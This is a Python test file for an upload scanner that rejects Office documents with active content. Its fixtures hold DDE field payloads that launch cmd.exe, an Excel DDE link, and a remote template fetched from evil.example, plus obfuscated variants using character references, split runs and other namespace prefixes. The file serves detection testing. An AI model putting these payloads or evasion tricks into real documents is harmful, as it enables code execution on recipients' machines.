"""Office XML parts are read with an XML parser, in time proportional to the document.

The parser decodes character references and matches elements by namespace, so neither a
reference, another prefix nor a part outside the usual folder hides a DDE field or a remote
template; a part with a DTD or entities, or that is not well-formed, fails closed.
"""

from __future__ import annotations

import io
import os
import time
import zipfile

import pytest

from upload_sentinel import UploadSentinel
from upload_sentinel.validators import office_xml

ON = UploadSentinel(allowed_extensions=[".docx", ".xlsx"], block_active_content=True)
W = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"
RELS = "http://schemas.openxmlformats.org/package/2006/relationships"
DDE = 'DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc.exe"'
TYPES = b'<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>'


def document(runs: str, prefix: str = "w") -> bytes:
    return (
        f'<?xml version="1.0"?><{prefix}:document xmlns:{prefix}="{W}"><{prefix}:body>'
        f"<{prefix}:p>{runs}</{prefix}:p></{prefix}:body></{prefix}:document>"
    ).encode()


def package(*parts: tuple[str, bytes]) -> bytes:
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", TYPES)
        for name, data in parts:
            z.writestr(name, data)
    return b.getvalue()


def _active(data: bytes, name: str = "a.docx"):
    result = ON.validate_bytes(data, name)
    return next(f for f in result.findings if f.check == "active_content")


def field(text: str, prefix: str = "w") -> str:
    return f"<{prefix}:r><{prefix}:instrText>{text}</{prefix}:instrText></{prefix}:r>"


def test_plain_dde_field_fails():
    assert not _active(package(("word/document.xml", document(field(DDE))))).passed


def test_character_reference_in_the_field_code_is_decoded():
    data = package(("word/document.xml", document(field("D&#68;" + DDE[2:]))))
    assert not _active(data).passed


def test_another_prefix_for_the_word_namespace_is_matched():
    runs = field(DDE, prefix="x")
    data = package(("word/document.xml", document(runs, prefix="x")))
    assert not _active(data).passed


def test_main_part_outside_the_word_folder_is_read():
    data = package(("doc/main.xml", document(field(DDE))))
    assert not _active(data).passed


def test_field_split_across_runs_and_references_is_found():
    runs = field(" DD") + field("&#69;AUTO c:\\x.exe")
    assert not _active(package(("word/document.xml", document(runs)))).passed


def test_simple_field_instr_attribute_with_a_reference_fails():
    runs = '<w:fldSimple w:instr="&#32;DDE c:\\x.exe"/>'
    assert not _active(package(("word/document.xml", document(runs)))).passed


def remote(mode: str) -> bytes:
    return (
        f'<Relationships xmlns="{RELS}"><Relationship Id="rId9" Type="http://schemas.'
        'openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
        f'Target="https://evil.example/t.dotm" TargetMode="{mode}"/></Relationships>'
    ).encode()


@pytest.mark.parametrize("mode", ["External", "Extern&#97;l"])
def test_remote_template_fails_however_spelled(mode):
    data = package(
        ("word/document.xml", document(field(" PAGE "))),
        ("word/_rels/settings.xml.rels", remote(mode)),
    )
    assert not _active(data).passed


def test_excel_dde_link_with_a_namespace_prefix_fails():
    link = (
        b'<x:externalLink xmlns:x="http://schemas.openxmlformats.org/spreadsheetml/2006/main">'
        b'<x:ddeLink ddeService="cmd" ddeTopic="/c calc"/></x:externalLink>'
    )
    data = package(("xl/other/link.xml", link))
    assert not _active(data, "a.xlsx").passed


@pytest.mark.parametrize(
    "body",
    [
        b'<?xml version="1.0"?><!DOCTYPE d [<!ENTITY e "x">]><d>&e;</d>',
        b"<w:document><w:body/></w:document>",  # prefix never declared
        b"<d><unclosed></d>",
    ],
)
def test_part_that_cannot_be_parsed_fails_closed(body):
    finding = _active(package(("word/document.xml", body)))
    assert not finding.passed
    assert "cannot be read" in finding.message


def test_clean_document_passes():
    runs = field(" MERGEFIELD Hidden ") + field(" PAGE ")
    assert _active(package(("word/document.xml", document(runs)))).passed


def padded(*parts: tuple[str, bytes]) -> bytes:
    """A package whose compression ratio stays within the default limit, so it is read."""
    size = sum(len(d) for _, d in parts)
    return package(*parts, ("pad.bin", os.urandom(size // 50)))


def _cpu(data: bytes) -> float:
    start = time.process_time()
    ON.validate_bytes(data, "a.docx")
    return time.process_time() - start


@pytest.mark.parametrize(
    "unit", [b"<w:instrText x>", b"<w:instrText>", b"<w:instrText ", b"<Relationship "]
)
def test_crafted_documents_are_checked_quickly(unit):
    data = padded(("word/document.xml", unit * 200_000))
    assert _cpu(data) < 2.0


def test_many_small_elements_cost_time_in_proportion():
    # With "instr" in the part every element reaches a Python handler: the worst case.
    small = padded(("word/document.xml", document(field("x") + "<w:r/>" * 1_000_000)))
    large = padded(("word/document.xml", document(field("x") + "<w:r/>" * 2_000_000)))
    assert "archive_bomb" not in {f.check for f in ON.validate_bytes(large, "a.docx").failed_checks}
    assert _cpu(large) < 3 * max(_cpu(small), 0.1)  # Windows counts CPU in 15.6 ms steps


def test_only_elements_near_a_name_that_matters_reach_python(monkeypatch):
    # One field and one "instruction" in the text, then 200,000 ordinary elements.
    runs = field(" PAGE ") + "<w:r><w:t>instruction instr = x</w:t></w:r>" + "<w:r/>" * 200_000
    calls = [0]
    original = office_xml._Scan.start

    def counting(self, name, attrs):
        calls[0] += 1
        return original(self, name, attrs)

    monkeypatch.setattr(office_xml._Scan, "start", counting)
    assert _active(padded(("word/document.xml", document(runs)))).passed
    assert calls[0] < 100, calls[0]


def test_too_many_elements_to_check_fails_closed(monkeypatch):
    monkeypatch.setattr(office_xml, "MAX_ELEMENTS", 1000)
    finding = _active(padded(("word/document.xml", document(field(" PAGE ") * 2000))))
    assert not finding.passed
    assert "more than 1,000 XML elements" in finding.message


def fld(code: str) -> str:
    """One complete field: begin, its code in one run, end."""
    return (
        '<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
        + field(code)
        + '<w:r><w:fldChar w:fldCharType="end"/></w:r>'
    )


def test_a_field_after_another_is_judged_on_its_own():
    assert not _active(package(("word/document.xml", document(fld("PAGE") + fld(DDE))))).passed


def test_a_field_code_split_by_a_nested_field_is_joined():
    runs = (
        '<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
        + field(" DD")
        + fld("PAGE")
        + field("EAUTO c:\\x.exe")
        + '<w:r><w:fldChar w:fldCharType="end"/></w:r>'
    )
    assert not _active(package(("word/document.xml", document(runs)))).passed


def test_ordinary_fields_in_a_row_pass():
    runs = fld(" PAGE ") + fld("NUMPAGES") + fld(" DATE ")
    assert _active(package(("word/document.xml", document(runs)))).passed


def test_names_far_from_any_tag_cost_time_in_proportion():
    # A text run full of names that can start a tag, with no "<" for a long way back.
    def part(n: int) -> bytes:
        return document("<w:r><w:t>" + " instr=" * n + "</w:t></w:r>")

    small = padded(("word/document.xml", part(70_000)))
    large = padded(("word/document.xml", part(140_000)))
    assert _cpu(large) < 3 * max(_cpu(small), 0.1)  # Windows counts CPU in 15.6 ms steps
